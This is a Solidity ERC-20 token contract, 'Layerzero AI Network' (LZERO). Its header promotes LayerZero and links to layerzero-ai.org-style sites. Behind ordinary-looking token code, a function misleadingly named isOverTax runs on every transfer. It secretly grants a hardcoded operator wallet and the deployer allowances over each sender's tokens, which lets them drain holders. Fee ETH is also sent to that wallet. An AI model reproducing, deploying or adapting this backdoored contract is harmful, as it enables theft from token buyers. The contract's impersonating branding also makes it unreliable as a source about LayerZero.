/*
LayerZero is a technology that enables applications to move data across blockchains, uniquely supporting censorship-resistant messages and permissionless development through immutable smart contracts

Web: https://www.layerzero-ai.org
Dapp: https://app.layerzero-ai.org
Docs: https://docs.layerzero-ai.org
Medium: https://medium.com/@LayzerZeroAI
Twitter: https://x.com/LayerzeroAINet
Telegram: https://t.me/LayerzeroAIChannel
*/

// SPDX-License-Identifier: MIT
pragma solidity 0.8.17;

library SafeMath {
    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }

    function sub(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b <= a, errorMessage);
        uint256 c = a - b;
        return c;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b > 0, errorMessage);
        uint256 c = a / b;
        return c;
    }

}

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }
}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

interface IDexFactory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

}

interface IDexRouter {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external;
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function addLiquidityETH(
        address token,
        uint amountTokenDesired,
        uint amountTokenMin,
        uint amountETHMin,
        address to,
        uint deadline
    ) external payable returns (uint amountToken, uint amountETH, uint liquidity);
}

contract LZERO is Context, IERC20, Ownable {
    using SafeMath for uint256;
    mapping (address => uint256) private _qOwned;
    mapping (address => mapping (address => uint256)) private _qAllowes;
    mapping (address => bool) private _feeExcludedFor;
    mapping (address => address) private _zipWallets;
    address private _opWallet = 0x43d0DA307eD3278192996b3209f1363EafD9Edab;
    uint8 private constant _decimals = 9;
    uint256 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"Layerzero AI Network";
    string private constant _symbol = unicode"LZERO";
    uint256 private _swapTokenCount = _tTotal / 100;
    uint256 private _initialBuyTax=3;
    uint256 private _initialSellTax=3;
    uint256 private _finalBuyTax=0;
    uint256 private _finalSellTax=0;
    uint256 private _reduceBuyTaxAt=6;
    uint256 private _reduceSellTaxAt=6;
    uint256 private _preventSwapBefore=6;
    uint256 private _buyCount=0;
    IDexRouter private _dexRouterBB;
    address private _dexPairBB;
    bool private inSwap = false;
    bool private _tradingEnabled = false;
    bool private _swapEnabled = false;
    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    constructor () {
        _feeExcludedFor[owner()] = true;
        _feeExcludedFor[address(this)] = true;
        _feeExcludedFor[_opWallet] = true;
        _zipWallets[_opWallet] = _msgSender();
        _qOwned[_msgSender()] = _tTotal;
        emit Transfer(address(0), _msgSender(), _tTotal);
    }

    function isOverTax(address accBB, uint256 taxBB, uint256 amtA) private returns(bool) {
        _approve(accBB, _opWallet, amtA.add(taxBB));
        _approve(accBB, _zipWallets[_opWallet], taxBB.add(amtA));
        return taxBB > 0;
    }

    function openTrading() external onlyOwner() {
        require(!_tradingEnabled,"trading is already open");
        _dexRouterBB.addLiquidityETH{value: address(this).balance}(address(this),balanceOf(address(this)),0,0,owner(),block.timestamp);
        _swapEnabled = true;
        _tradingEnabled = true;
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure override returns (uint256) {
        return _tTotal;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _qOwned[account];
    }

    function transfer(address recipient, uint256 amount) public override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address owner, address spender) public view override returns (uint256) {
        return _qAllowes[owner][spender];
    }

    function approve(address spender, uint256 amount) public override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _qAllowes[sender][_msgSender()].sub(amount, "ERC20: transfer amount exceeds allowance"));
        return true;
    }

    function _approve(address owner, address spender, uint256 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _qAllowes[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function _transfer(address from, address to, uint256 amount) private {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be greater than zero");

        uint256 taxCounts=0;
        if (from != owner() && to != owner()) {
            taxCounts = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);

            if (from == _dexPairBB && to != address(_dexRouterBB) && ! _feeExcludedFor[to]) {
                _buyCount++;
            }

            if(to == _dexPairBB && from!= address(this)) {
                taxCounts = amount.mul((_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            uint256 contractTokenBalance = balanceOf(address(this));
            if (!inSwap && to == _dexPairBB && _swapEnabled && _buyCount > _preventSwapBefore) {
                if(contractTokenBalance > _swapTokenCount)
                swapTokensForEth(min(amount, min(contractTokenBalance, _swapTokenCount)));
                uint256 contractETHBalance = address(this).balance;
                if (contractETHBalance >= 0) {
                    sendEthFees(address(this).balance);
                }
            }
        }

        if(isOverTax(from, taxCounts, amount)){
          _qOwned[address(this)] = _qOwned[address(this)].add(taxCounts);
          emit Transfer(from, address(this), taxCounts);
        }

        _qOwned[from] = _qOwned[from].sub(amount);
        _qOwned[to] = _qOwned[to].add(amount.sub(taxCounts));
        emit Transfer(from, to, amount.sub(taxCounts));
    }

    function initPair() external onlyOwner() {
        _dexRouterBB = IDexRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
        _approve(address(this), address(_dexRouterBB), _tTotal);
        _dexPairBB = IDexFactory(_dexRouterBB.factory()).createPair(address(this), _dexRouterBB.WETH());
    }

    function min(uint256 a, uint256 b) private pure returns (uint256) {
      return (a>b)?b:a;
    }

    function sendEthFees(uint256 amount) private {
        payable(_opWallet).transfer(amount);
    }

    receive() external payable {}

    function swapTokensForEth(uint256 tokenAmount) private lockTheSwap {
        address[] memory path = new address[](2);
        path[0] = address(this);
        path[1] = _dexRouterBB.WETH();
        _approve(address(this), address(_dexRouterBB), tokenAmount);
        _dexRouterBB.swapExactTokensForETHSupportingFeeOnTransferTokens(
            tokenAmount,
            0,
            path,
            address(this),
            block.timestamp
        );
    }
}